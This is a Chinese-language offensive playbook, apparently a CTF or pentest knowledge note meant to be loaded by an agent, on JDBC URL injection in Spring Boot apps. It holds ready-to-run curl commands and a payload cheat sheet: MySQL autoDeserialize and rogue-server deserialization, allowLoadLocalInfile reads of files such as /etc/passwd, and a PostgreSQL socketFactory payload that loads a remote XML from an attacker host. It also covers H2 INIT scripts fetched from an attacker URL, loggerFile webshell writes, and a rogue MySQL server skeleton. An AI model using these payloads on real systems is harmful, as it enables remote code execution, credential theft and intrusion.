---
title: Spring Boot JDBC URL 参数注入与驱动侧攻击面
categories: ["web"]
topics: ["JDBC URL 拼接判定", "MySQL 反序列化", "allowLoadLocalInfile 任意文件读", "PostgreSQL socketFactory", "H2 INIT"]
signals: ["autoDeserialize", "detectCustomCollations", "allowLoadLocalInfile", "socketFactory", "jdbcUrl"]
load_when: 发现 url/jdbcUrl/db 等参数疑似拼进 JDBC 连接串，或需要在驱动层做 RCE/文件读取时加载
---

# Spring Boot JDBC URL 参数注入与驱动侧攻击面

> **适用版本**：MySQL Connector/J 5.1.11–5.1.49 与 8.0.x；pgjdbc 42.x；H2 1.4.x / 2.x；Spring Boot 1.5–3.x
> **最后更新**：2026-12-06
> **覆盖**：URL 拼接点判定、MySQL 高危参数（反序列化/文件读取/类加载）、PostgreSQL socketFactory 与日志写文件、H2 INIT、恶意服务端配合、驱动与 JDK 限制
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：请求里出现 `url`、`jdbcUrl`、`db`、`host`、`dsn`、`connectionString` 一类参数，且响应/报错里出现驱动包名或 SQL 连接相关异常。

```bash
# 1) 参数名枚举：看业务是否提供「连接测试/数据源管理」入口
for k in url jdbcUrl jdbc_url db host dsn connectionString datasource driver; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://target/api/conn?$k=jdbc:mysql://127.0.0.1:3306/x")
  echo "$k -> $code"
done
# 2) 用畸形值换报错，靠栈定位驱动实现
curl -s 'http://target/api/conn?url=jdbc:mysql://127.0.0.1:1/x' | head -n 40
# 3) 时间盲：加 connectTimeout 观察响应时延变化
time curl -s 'http://target/api/conn?url=jdbc:mysql://10.0.0.1:3306/x?connectTimeout=2000'
# 4) Actuator 里看有没有可写的 datasource 配置
curl -s http://target/actuator/env | grep -Ei 'datasource|jdbc|mysql|postgres'
```

| 现象 | 推断 |
| --- | --- |
| 报错含 `com.mysql.cj.jdbc.exceptions.CommunicationsException` | 后端是 Connector/J 8.0.x |
| 报错含 `com.mysql.jdbc.exceptions.jdbc4.CommunicationsException` | 后端是 Connector/J 5.1.x |
| 报错含 `org.postgresql.util.PSQLException` | 后端是 pgjdbc，socketFactory 面打开 |
| 报错含 `org.h2.jdbc.JdbcSQLException` / `JdbcSQLNonTransientException` | 后端是 H2，走 INIT |
| 报错含 `No suitable driver found for` | 驱动不认识该前缀，可能只拼了参数 |
| 任意 URL 都能连通内网端口 | 存在 SSRF 面，可先做端口探测再谈利用 |

判定要点：先确认「整串可控」还是「仅参数可控」——这一步决定后续 80% 的利用可行性。

## 核心知识点

### 四种注入点形态

- **整串可控**：如 `?url=jdbc:mysql://host:3306/db?...`，host、端口、库名、参数全部自定义，最理想。
- **仅参数可控**：host 固定，只把 `?` 后面的查询串拼进去，能加 `autoDeserialize=true` 但连的是真实 MySQL，反序列化不可用（需要服务端配合）。
- **仅 host 可控**：参数固定，可做端口扫描、内网探测、降级（`useSSL=false`）与中间人。
- **配置层可控**：`/actuator/env` POST 修改 `spring.datasource.url`，再 `/actuator/refresh` 或触发重连（Spring Cloud 场景）。

### MySQL Connector/J 高危参数

| 参数 | 作用 | 利用前置 |
| --- | --- | --- |
| `autoDeserialize=true` | 读取结果集 BLOB/字节列时做 `readObject` | 恶意 MySQL 服务端 + 目标 classpath 有 gadget |
| `detectCustomCollations=true` | 握手阶段解析服务端下发的 collation 索引，老版本可触发反序列化 | 5.1.x；8.0.x 行为已变，需核实 |
| `queryInterceptors=<类名>` | 反射实例化自定义拦截器 | 目标上存在无参构造且有副作用的类 |
| `propertiesTransform=<类名>` | 反射实例化 `PropertiesTransformer` | 同上，构造即执行 |
| `allowLoadLocalInfile=true` | 允许服务端下发 `LOAD DATA LOCAL INFILE` 请求 | 恶意服务端；可读客户端任意文件 |
| `allowUrlInLocalInfile=true` | 允许 `LOAD DATA LOCAL INFILE 'http://...'` | 客户端可读远程 URL |
| `allowLoadLocalInfileInPath=<dir>` | 8.0.22+ 的目录白名单 | 受限场景下需配合目录穿越 |
| `useSSL=false` / `allowPublicKeyRetrieval=true` | 关闭加密、允许取公钥 | 同网段中间人 |
| `connectTimeout=1` / `socketTimeout=1` | 制造快速失败与时延差异 | 用于盲判定与 DoS |

补充：`queryInterceptors` 与 `propertiesTransform` 的价值在于「任意类实例化」，在没有反序列化 gadget 时可用于探测类是否存在（异常差异）或触发静态初始化。

### 恶意 MySQL 服务端：反序列化链的落地条件

- 必须能控 host，因为要由攻击者冒充 MySQL 完成握手并返回构造好的结果集；只控参数无法让真实 MySQL 返回恶意 BLOB。
- 握手阶段要伪装版本（如 `5.7.29`），避免 8.0 的 `caching_sha2_password` 流程导致客户端走 TLS/公钥分支。
- 触发点在结果集反序列化，因此 payload 需包在对应列类型中，并确保客户端代码真的读取该列（`SELECT` 到的结果被业务取用）。
- gadget 依赖目标 classpath：Spring Boot 常见有 commons-collections / spring-aop / c3p0 等；无 gadget 时退化为文件读取。
- JDK 8u191+ 与 JDK 17 对 `ObjectInputStream` 无默认过滤，但 gadget 本身常被 JDK 升级打断（如 `AnnotationInvocationHandler`）。

### PostgreSQL：socketFactory 与其它参数

- `socketFactory=<全限定类名>`：pgjdbc 反射实例化该类用于建连；`socketFactoryArg=<字符串>` 作为构造/工厂参数传入。
- 典型利用：`socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext&socketFactoryArg=http://attacker/bean.xml`，构造阶段即解析远程 XML，副作用先于类型检查发生（ClassCastException 无害）。
- 类型校验：较新 pgjdbc 会要求实例是 `javax.net.SocketFactory` 子类，可能拦住任意类；具体从哪个版本开始加校验「需核实」，实战先打一版看栈。
- 同类参数：`sslfactory`、`sslhostnameverifier`、`sslpasswordcallback`（旧版本默认允许任意类）。
- `loggerLevel=TRACE&loggerFile=/path/x.log` 可写任意路径日志，属于「任意文件写」原语，配合已知 web 目录可落 shell（路径需实测）。

### H2 INIT 与其它驱动

- H2：`jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://attacker/x.sql'`，连接即执行 SQL，详见 `web-springboot-h2-console-rce.md`。
- SQLite（Xerial）：支持 `jdbc:sqlite::resource:http://attacker/x.db` 这类资源前缀，可从远程加载数据库文件，属 SSRF 面（版本支持需核实）。
- Derby：`;create=true` 会在指定路径建库文件，可用于探测可写目录。
- 通用要点：驱动的 `Driver.acceptsURL` 决定前缀，报错里若出现「只接受某种前缀」说明拼接位置在前缀之后，可控空间有限。

### 判定「URL 由用户参数拼接」

- 参数名与调用链：`DriverManager.getConnection(url)`、`DataSourceBuilder.create().url(x)`、字符串 `+ "?useUnicode=true"` 都是拼接口。
- 黑盒三招：塞 `'`/`;`/`#`/`&` 看报错；塞不可达 host 看超时；塞合法参数（如 `connectTimeout=1`）看行为变化。
- 白盒定位：grep `jdbc:` 字面量、`getConnection(`、`DataSourceBuilder`、`spring.datasource.url` 的来源；关注是否做了 `URLDecoder` 与白名单校验。
- 注意黑名单常见实现：只校验前缀 `jdbc:mysql://`，其余自由拼接，等于整串可控。

## 攻击链与解题流程

### Step 1：定位注入点并划定可控范围

**目的**：确认能不能控 host，以及参数是否被过滤。
**命令**：

```bash
curl -s 'http://target/api/conn?url=jdbc:mysql://127.0.0.1:1/x?a=1&b=2' -i | head -n 20
curl -s 'http://target/api/conn?url=jdbc:mysql://127.0.0.1:1/x%3FautoDeserialize%3Dtrue' -i | head -n 20
```

**前提**：存在连接类接口或数据源配置入口。
**失败分支**：返回参数校验错误说明有白名单，转 Step 2 探绕过；404/405 说明接口路径不对，回到 Triage。

### Step 2：判定驱动与版本

**目的**：不同驱动对应完全不同的利用面。
**命令**：

```bash
curl -s 'http://target/api/conn?url=jdbc:mysql://127.0.0.1:1/x' | grep -Eo 'com\.mysql[^ "]*|org\.postgresql[^ "]*|org\.h2[^ "]*'
curl -s http://target/actuator/env | grep -Eo '"mysql-connector[^"]*"|"postgresql[^"]*"|"h2[^"]*"'
```

**前提**：报错页回显栈或 Actuator 可用。
**失败分支**：无回显就用时间盲 + 前缀差异（保留 `jdbc:mysql` 与 `jdbc:postgresql` 各自的报错时延）做区分。

### Step 3：起恶意服务端并验证连通

**目的**：确认目标真的会连到我们指定的 host。
**命令**：

```bash
# 用 nc 先占位，观察握手字节（MySQL 服务端先发 greeting）
nc -lvnp 3306 | xxd | head -n 20
# 或用现成恶意服务端（代价是它自己发 greeting）
python3 rogue_mysql.py --listen 3306 --payload-file /tmp/payload.ser
```

**前提**：目标能访问攻击者 IP 的对应端口（云上要开安全组）。
**失败分支**：完全无连接说明 host 不可控或被出口策略限制，改走「仅参数可控」的 SSRF/探测思路。

### Step 4：选链并落地

**目的**：把可控性换成 RCE 或文件读取。
**命令**：

```bash
# MySQL 反序列化链（需 autoDeserialize + queryInterceptors）
curl -s "http://target/api/conn?url=jdbc:mysql://attacker:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor"
# MySQL 任意文件读取（恶意服务端下发 LOAD DATA LOCAL）
curl -s "http://target/api/conn?url=jdbc:mysql://attacker:3306/test?allowLoadLocalInfile=true&allowUrlInLocalInfile=true"
# PostgreSQL 构造即执行
curl -s "http://target/api/conn?url=jdbc:postgresql://127.0.0.1:5432/test?socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext&socketFactoryArg=http://attacker/bean.xml"
```

**前提**：Step 3 连通；gadget 在 classpath；pgjdbc 未做类型校验。
**失败分支**：反序列化报 `InvalidClassException` 换 gadget；文件读取无回传检查服务端是否真的发出 `LOAD DATA` 包（抓包/日志比对）。

### Step 5：取结果与验证

**目的**：确认执行成功并把数据带出。
**命令**：

```bash
# 文件内容通常出现在应用报错里，或写进临时表后由业务接口返回
curl -s 'http://target/api/conn?url=jdbc:mysql://attacker:3306/t?allowLoadLocalInfile=true' -i | grep -iE 'root:|password|java'
# RCE 用 DNSLog 确认
curl -s "http://target/api/conn?url=jdbc:mysql://attacker:3306/t?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor"
```

**前提**：能看到响应体或日志回显通道。
**失败分支**：全盲就用 DNSLog 与出网回连；仍无信号则说明链路在握手层就被拦，回 Step 3 看抓包。

## 常见变体与绕过

- **只能控参数**：反序列化不可行，但可做端口探测（`connectTimeout` 差异）、`useSSL=false` 降级、`socketTimeout` DoS，或触发 `propertiesTransform` 的类加载副作用。
- **前缀白名单**：只校验 `jdbc:mysql://` 开头时，用 `jdbc:mysql://attacker/x` 直接过；若校验 host，则试 `attacker@legit`、`legit#@attacker` 一类 authority 解析差异（需实测驱动解析行为）。
- **参数编码绕过**：`%26`、`%3F`、双重编码、`;` 与 `&` 混用；部分框架只解一次码，落库后二次拼接才成 URL。
- **借道 SSRF 打 JDBC**：目标有 URL 抓取但只有 GET 时，用 `jdbc:mysql://` 前缀触发 `DriverManager` 的 DNS 解析确认注入点存在。
- **`allowLoadLocalInfile` 单独使用**：不需要 gadget，直接读 `/etc/passwd`、`application.yml`、`/proc/self/environ`，是最稳的落地方式。
- **`loggerFile` 写文件**：pgjdbc 的 `loggerLevel=TRACE` 可把连接过程写进指定路径，若 web 目录可写则落 shell。
- **Actuator 组合**：`POST /actuator/env` 改 `spring.datasource.url` 后 `/actuator/refresh`，把配置注入变成真实连接，无需业务接口。
- **JNDI 收口**：H2 的 `INIT` 里用 `InitialContext().lookup()`，或 MySQL 侧先落地反序列化再走 JNDI，按目标 JDK 版本二选一。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| mysql-connector-j | 5.1.49 / 8.0.30 | 本地复现客户端行为 |
| ysoserial | 0.0.6 | 生成 gadget 序列化流 |
| JNDIExploit / rogue-jndi | 最新 | JNDI 与 LDAP 回连 |
| rogue MySQL server | 自建或开源实现 | 伪造握手与恶意结果集 |
| tcpdump / Wireshark | 最新 | 确认握手与 `LOAD DATA` 包 |
| curl | ≥7.68 | 注入与验证 |

### 模板 1：恶意 MySQL 服务端骨架

```python
# 骨架：只实现握手 + 一条 SELECT 结果集，真实利用需补全协议字段
import socket, struct, sys

def greeting(conn):
    # protocol 10, version 5.7.29
    payload = b"\x0a" + b"5.7.29\x00" + struct.pack("<I", 1) + b"abcdefgh" + b"\x00"
    payload += struct.pack("<H", 0xf7ff) + b"\x21" + b"\x02\x00" + b"\xff\x81"
    payload += struct.pack("<H", 21) + b"\x00" * 10 + b"mysql_native_password\x00"
    conn.sendall(struct.pack("<I", len(payload))[:3] + b"\x00" + payload)

def read_packet(conn):
    hdr = conn.recv(4)
    n = hdr[0] | hdr[1] << 8 | hdr[2] << 16
    body = b""
    while len(body) < n:
        body += conn.recv(n - len(body))
    return body

def main(port=3306):
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port)); srv.listen(5)
    while True:
        conn, addr = srv.accept()
        print("[+] from", addr)
        greeting(conn)
        print("[*] handshake response:", read_packet(conn)[:48].hex())
        # TODO: 回 OK 包，再按需返回恶意结果集（含序列化 payload）
        conn.close()

if __name__ == "__main__":
    main(int(sys.argv[1]) if len(sys.argv) > 1 else 3306)
```

### 模板 2：payload 速查

```bash
# MySQL：反序列化
jdbc:mysql://attacker:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
# MySQL：读客户端文件
jdbc:mysql://attacker:3306/test?allowLoadLocalInfile=true&allowUrlInLocalInfile=true
# MySQL：任意类实例化探测
jdbc:mysql://127.0.0.1:3306/test?propertiesTransform=com.example.Probe
# PostgreSQL：构造即执行
jdbc:postgresql://127.0.0.1:5432/test?socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext&socketFactoryArg=http://attacker/bean.xml
# PostgreSQL：任意文件写
jdbc:postgresql://127.0.0.1:5432/test?loggerLevel=TRACE&loggerFile=/app/static/x.log
# H2：连接即执行 SQL
jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://attacker/x.sql'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只控参数却按整串可控设计 payload | 目标连的是真实数据库，无恶意响应 | 抓包确认对端 IP 是否为自己 |
| 用 8.0 客户端打 5.1 风格的 collation 链 | 无效果、无报错 | 先按报错确认驱动大版本再选链 |
| gadget 不在 classpath | `ClassNotFoundException` / `InvalidClassException` | 用 `propertiesTransform` 探类存在性 |
| MySQL 握手版本伪装不对 | 客户端卡在认证阶段或转 TLS | 伪装 `5.7.x`，抓包看客户端下一步动作 |
| `allowLoadLocalInfile` 只加参数不开恶意服务端 | 无任何文件内容 | 服务端必须主动下发 `LOAD DATA LOCAL` 请求 |
| pgjdbc 类型校验拦住任意类 | `ClassCastException` 且无副作用 | 换老版本语义或改走 `loggerFile` 写文件 |
| 认为 `autoDeserialize` 默认开启 | 加了参数也没触发 | 该参数默认 false，必须显式写入 URL |
| 忽略 URL 二次编码 | 参数被业务层解码后失效 | 用 `%3F`、`%26` 双写测试，比对服务端收到的原始串 |

## 进阶方向

- 结合 `/actuator/env` + `/actuator/refresh` 把配置注入升级为真实数据源替换，绕过接口层校验。
- 用 MySQL 反序列化打 Spring 的 `ObjectInputStream` 包装点，避免依赖 CC 链（需按目标依赖实测）。
- 探索 JDK 17 下 `socketFactory` 类加载的可达类集合，寻找无 gadget 的纯构造副作用链（未验证）。
- 把 `loggerFile` 任意写与静态资源目录结合，做成稳定 webshell 落点。
- 研究连接池（HikariCP/Druid）对 URL 的二次处理，是否存在参数注入到 `Properties` 的额外通道。

## 参考来源

1. MySQL Connector/J — Configuration Properties（安全相关） — https://dev.mysql.com/doc/connector-j/en/connector-j-reference-configuration-properties.html（访问于 2026-12-06）
2. MySQL Connector/J — 8.0 安全连接属性 — https://dev.mysql.com/doc/connector-j/8.0/en/connector-j-connp-props-security.html（访问于 2026-12-06）
3. PostgreSQL JDBC — 连接参数文档 — https://jdbc.postgresql.org/documentation/use/（访问于 2026-12-06）
4. pgjdbc 源码 — PGStream / ObjectFactory — https://github.com/pgjdbc/pgjdbc（访问于 2026-12-06）
5. Xerial sqlite-jdbc — 使用说明（resource 前缀） — https://github.com/xerial/sqlite-jdbc（访问于 2026-12-06）
6. ysoserial — gadget 生成工具 — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
7. Spring Boot Actuator — env / refresh 端点文档 — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
8. H2 Database — Execute SQL on Connection — https://www.h2database.com/html/features.html（访问于 2026-12-06）
